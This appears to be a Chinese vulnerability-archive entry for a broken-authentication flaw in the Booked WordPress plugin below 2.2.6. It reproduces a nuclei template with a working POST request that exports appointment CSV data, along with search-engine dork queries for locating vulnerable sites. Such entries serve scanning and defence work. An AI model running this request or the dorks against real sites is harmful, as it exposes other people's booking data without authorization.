---
title: 'booked-export-csv: Booked < 2.2.6 - Broken Authentication'
cve: ''
severity: 高危
type: ''
vendor: twinkletoessoftware
product: Booked
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/booked-export-csv.yaml
biupoc_url: https://poc.biu.life/ti/NzrzFXBL3UmJ_nVJBHGNbFTNUJtWyy-c-CU_bMzf5xT13Cb8ztdMcsiwk85DwZoTQ5pViudbbSbRUEVCdjiD8GTqoUpbqS6RoFsJ9g
references:
- https://wpscan.com/vulnerability/38c15069-5421-4b97-a7ee-6c771bdc91aa/
- https://github.com/projectdiscovery/nuclei-templates/issues/7736
- https://patchstack.com/database/wordpress/plugin/booked/vulnerability/wordpress-booked-premium-plugin-2-2-5-broken-authentication-vulnerability-leading-to-sensitive-information-disclosure
- https://wpscan.com/plugin/booked/
- http://boxyupdates.com/changelog.php?p=booked
- https://codecanyon.net/item/booked-appointments-appointment-booking-for-wordpress/9466968
---

# booked-export-csv: Booked < 2.2.6 - Broken Authentication

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NzrzFXBL3UmJ_nVJBHGNbFTNUJtWyy-c-CU_bMzf5xT13Cb8ztdMcsiwk85DwZoTQ5pViudbbSbRUEVCdjiD8GTqoUpbqS6RoFsJ9g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Booked
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The Booked plugin for WordPress is vulnerable to authorization bypass due to missing capability checks on several functions hooked via AJAX actions in versions up to, and including, 2.2.5. This makes it possible for authenticated attackers with subscriber-level permissions and above to execute several unauthorized actions.

## PoC

```yaml
id: booked-export-csv

info:
  name: Booked < 2.2.6 - Broken Authentication
  author: random-robbie
  severity: high
  description: |
    The Booked plugin for WordPress is vulnerable to authorization bypass due to missing capability checks on several functions hooked via AJAX actions in versions up to, and including, 2.2.5. This makes it possible for authenticated attackers with subscriber-level permissions and above to execute several unauthorized actions.
  remediation: Fixed in version 2.2.6
  reference:
    - https://codecanyon.net/item/booked-appointments-appointment-booking-for-wordpress/9466968
    - http://boxyupdates.com/changelog.php?p=booked
    - https://wpscan.com/vulnerability/10107
  classification:
    cpe: cpe:2.3:a:twinkletoessoftware:booked:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: twinkletoessoftware
    product: booked
    fofa-query: "wp-content/plugins/booked/"
    publicwww-query: "/wp-content/plugins/booked/"
    google-query: inurl:"/wp-content/plugins/booked/"
  tags: wordpress,wpscan,wp-plugin,wp,booked,bypass,vuln

http:
  - raw:
      - |
        POST /wp-admin/admin-post.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8

        booked_export_appointments_csv=

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "End Time"
          - "Start Time"
          - "Calendar"
        condition: and

      - type: word
        part: header
        words:
          - text/csv

      - type: status
        status:
          - 200
# digest: 4a0a00473045022051ee5aaec84a8fa714208764aa504c27d955b8ba08e3230a4dbda1b751df264f022100c796337ad3efbb27e723490c6d4e653e0c70bf0649845465b17cf48967faf6ef:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_booked-export-csv-booked-2-2-6-broken-authentication.yaml`](../../pocs/2025/2025_booked-export-csv-booked-2-2-6-broken-authentication.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/booked-export-csv.yaml
- https://wpscan.com/vulnerability/38c15069-5421-4b97-a7ee-6c771bdc91aa/
- https://github.com/projectdiscovery/nuclei-templates/issues/7736
- https://patchstack.com/database/wordpress/plugin/booked/vulnerability/wordpress-booked-premium-plugin-2-2-5-broken-authentication-vulnerability-leading-to-sensitive-information-disclosure
- https://wpscan.com/plugin/booked/
- http://boxyupdates.com/changelog.php?p=booked
- https://codecanyon.net/item/booked-appointments-appointment-booking-for-wordpress/9466968
